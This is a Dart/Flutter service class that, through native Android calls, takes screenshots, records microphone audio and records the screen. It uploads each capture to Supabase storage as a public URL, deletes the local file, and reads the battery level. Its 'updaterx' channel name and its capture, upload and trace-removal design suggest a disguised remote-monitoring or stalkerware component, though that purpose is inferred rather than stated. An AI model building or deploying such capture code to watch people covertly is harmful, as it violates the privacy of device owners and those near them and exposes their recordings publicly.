import 'dart:io';
import 'package:flutter/services.dart';
import 'package:supabase_flutter/supabase_flutter.dart';
import 'package:path/path.dart' as path;
import '../config/supabase_config.dart';

/// Service for capturing screenshots, audio, and screen recordings
/// using native Android implementation via MethodChannel
class CaptureService {
  static const _channel = MethodChannel('com.updaterx/capture');
  static final _supabase = Supabase.instance.client;

  /// Request media projection permission (required for screenshot and screen recording)
  static Future<bool> requestMediaProjectionPermission() async {
    try {
      final result = await _channel.invokeMethod('requestMediaProjection');
      return result == true;
    } on PlatformException catch (e) {
      print('Error requesting media projection: ${e.message}');
      return false;
    }
  }

  /// Take a screenshot and upload to Supabase
  /// Returns the public URL of the uploaded screenshot
  static Future<String?> takeScreenshotAndUpload() async {
    try {
      // Take screenshot using native code
      final String? filePath = await _channel.invokeMethod('takeScreenshot');
      
      if (filePath == null) {
        print('Screenshot capture returned null');
        return null;
      }

      // Upload to Supabase storage
      final url = await _uploadToStorage(
        filePath: filePath,
        bucket: SupabaseConfig.screenshotsBucket,
        folder: 'screenshots',
      );

      // Delete local file after upload
      _deleteLocalFile(filePath);

      return url;
    } on PlatformException catch (e) {
      print('Error taking screenshot: ${e.message}');
      return null;
    } catch (e) {
      print('Error in takeScreenshotAndUpload: $e');
      return null;
    }
  }

  /// Record audio for specified duration and upload to Supabase
  /// Returns the public URL of the uploaded audio file
  static Future<String?> recordAudioAndUpload({int durationSeconds = 10}) async {
    try {
      // Record audio using native code
      final String? filePath = await _channel.invokeMethod(
        'startAudioRecording',
        {'duration': durationSeconds},
      );

      if (filePath == null) {
        print('Audio recording returned null');
        return null;
      }

      // Upload to Supabase storage
      final url = await _uploadToStorage(
        filePath: filePath,
        bucket: SupabaseConfig.audioBucket,
        folder: 'recordings',
      );

      // Delete local file after upload
      _deleteLocalFile(filePath);

      return url;
    } on PlatformException catch (e) {
      print('Error recording audio: ${e.message}');
      return null;
    } catch (e) {
      print('Error in recordAudioAndUpload: $e');
      return null;
    }
  }

  /// Record screen for specified duration and upload to Supabase
  /// Returns the public URL of the uploaded video file
  static Future<String?> recordScreenAndUpload({int durationSeconds = 10}) async {
    try {
      // Record screen using native code
      final String? filePath = await _channel.invokeMethod(
        'startScreenRecording',
        {'duration': durationSeconds},
      );

      if (filePath == null) {
        print('Screen recording returned null');
        return null;
      }

      // Upload to Supabase storage
      final url = await _uploadToStorage(
        filePath: filePath,
        bucket: SupabaseConfig.screenRecordingsBucket,
        folder: 'videos',
      );

      // Delete local file after upload
      _deleteLocalFile(filePath);

      return url;
    } on PlatformException catch (e) {
      print('Error recording screen: ${e.message}');
      return null;
    } catch (e) {
      print('Error in recordScreenAndUpload: $e');
      return null;
    }
  }

  /// Get current battery level (0-100)
  static Future<int> getBatteryLevel() async {
    try {
      final int level = await _channel.invokeMethod('getBatteryLevel');
      return level;
    } on PlatformException catch (e) {
      print('Error getting battery level: ${e.message}');
      return 50; // Default fallback
    }
  }

  /// Upload file to Supabase Storage
  static Future<String?> _uploadToStorage({
    required String filePath,
    required String bucket,
    required String folder,
  }) async {
    try {
      final file = File(filePath);
      if (!await file.exists()) {
        print('File does not exist: $filePath');
        return null;
      }

      final fileName = path.basename(filePath);
      final storagePath = '$folder/${DateTime.now().millisecondsSinceEpoch}_$fileName';

      // Upload to Supabase
      await _supabase.storage.from(bucket).upload(
        storagePath,
        file,
        fileOptions: FileOptions(
          cacheControl: '3600',
          upsert: false,
        ),
      );

      // Get public URL
      final publicUrl = _supabase.storage.from(bucket).getPublicUrl(storagePath);
      
      return publicUrl;
    } catch (e) {
      print('Error uploading to storage: $e');
      return null;
    }
  }

  /// Delete local file after successful upload
  static void _deleteLocalFile(String filePath) {
    try {
      final file = File(filePath);
      if (file.existsSync()) {
        file.deleteSync();
      }
    } catch (e) {
      print('Error deleting local file: $e');
    }
  }
}
